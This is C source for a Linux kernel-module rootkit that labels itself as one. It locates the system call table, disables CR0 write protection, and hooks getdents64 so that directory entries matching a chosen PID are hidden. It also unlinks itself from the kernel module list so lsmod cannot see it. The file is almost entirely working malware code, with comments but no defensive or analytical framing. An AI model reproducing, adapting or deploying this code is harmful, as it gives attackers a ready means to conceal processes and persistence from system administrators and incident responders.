#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/syscalls.h>
#include <linux/unistd.h>
#include <linux/version.h>
#include <asm/paravirt.h>
#include <linux/kallsyms.h>
#include <linux/string.h>
#include <linux/moduleparam.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Vault-Ultra Reference");

// --- Definitions and Structures ---
// PID to hide, will be loaded as a module parameter
static char *hide_pid_str = "420";
module_param(hide_pid_str, charp, 0);
MODULE_PARM_DESC(hide_pid_str, "PID to hide from view");

// Helper struct for directory entries
struct linux_dirent64 {
    u64            d_ino;
    s64            d_off;
    unsigned short d_reclen;
    unsigned char  d_type;
    char           d_name[];
};

// --- System Call Hooking Prerequisites ---
// Address of the system call table
unsigned long *syscall_table;

// Original function pointer for getdents64
asmlinkage long (*orig_getdents64) (const struct pt_regs *);

// Function to find the System Call Table using kallsyms_lookup_name
unsigned long *find_syscall_table(void) {
    // kallsyms_lookup_name is the modern, more reliable way to get kernel symbols
    return (unsigned long *)kallsyms_lookup_name("sys_call_table");
}

// Function to allow writing to kernel memory (CR0 write protection disable)
static void make_rw(void) {
    write_cr0(read_cr0() & ~0x10000);
}

// Function to protect kernel memory (CR0 write protection enable)
static void make_ro(void) {
    write_cr0(read_cr0() | 0x10000);
}

// --- The Hooked System Call (Our Rootkit Payload) ---
asmlinkage long hook_getdents64(const struct pt_regs *regs) {
    // The syscall is invoked, and the results are returned as a list of directory entries.
    long ret = orig_getdents64(regs);

    // Check for success and valid buffer
    if (ret <= 0)
        return ret;

    // Buffer containing directory entries
    struct linux_dirent64 *dirent;
    long offset = 0;

    // Pointer to the start of the buffer
    char *dir_buf = (char *)regs->si;

    // Iterate through the directory entries in the buffer
    while (offset < ret) {
        dirent = (struct linux_dirent64 *)(dir_buf + offset);

        size_t hide_pid_len = strlen(hide_pid_str);

        // NOTE: This rootkit hides any directory that matches the PID, not just in /proc.
        // Reliably determining if the file descriptor corresponds to /proc from within
        // the syscall is complex and can be unreliable. A more advanced implementation
        // might involve inspecting the file path from the user-space process, but that
        // is beyond the scope of this example.
        if ((strncmp(dirent->d_name, hide_pid_str, hide_pid_len) == 0) &&
            (dirent->d_name[hide_pid_len] == '\0')) {
            // Found the entry. Remove it by moving the subsequent entries up.
            long reclen = dirent->d_reclen;
            long remaining = ret - (offset + reclen);

            // Move memory: source is the record after the one we hide
            memmove(dirent, (char *)dirent + reclen, remaining);
            ret -= reclen; // Shorten the total length of the buffer
            continue;      // Start the loop over with the same offset
        }
        offset += dirent->d_reclen;
    }

    return ret; // Return the modified length/buffer
}

// --- Module Initialization and Cleanup ---
static int __init rootkit_init(void) {
    // 1. Find the System Call Table
    syscall_table = find_syscall_table();
    if (!syscall_table) {
        printk(KERN_ERR "Vault: Syscall table not found.\n");
        return -ENOENT;
    }

    // 2. Hide the Module from the lsmod command
    // By unlinking the module's internal list structure from the kernel's list.
    list_del_init(&__this_module.list);

    // 3. Hook the System Call
    // Disable write protection for the System Call Table memory area
    make_rw();

    // Save the original function pointer
    orig_getdents64 = (void *)syscall_table[__NR_getdents64];

    // Replace the pointer with our hook function
    syscall_table[__NR_getdents64] = (unsigned long)hook_getdents64;

    // Re-enable write protection
    make_ro();

    printk(KERN_INFO "Vault: Rootkit initialized. PID %s hidden.\n", hide_pid_str);
    return 0;
}

static void __exit rootkit_exit(void) {
    // 1. Unhook the System Call
    // Re-enable write protection
    make_rw();

    // Restore the original function pointer
    syscall_table[__NR_getdents64] = (unsigned long)orig_getdents64;

    // Re-enable write protection
    make_ro();

    printk(KERN_INFO "Vault: Rootkit removed.\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
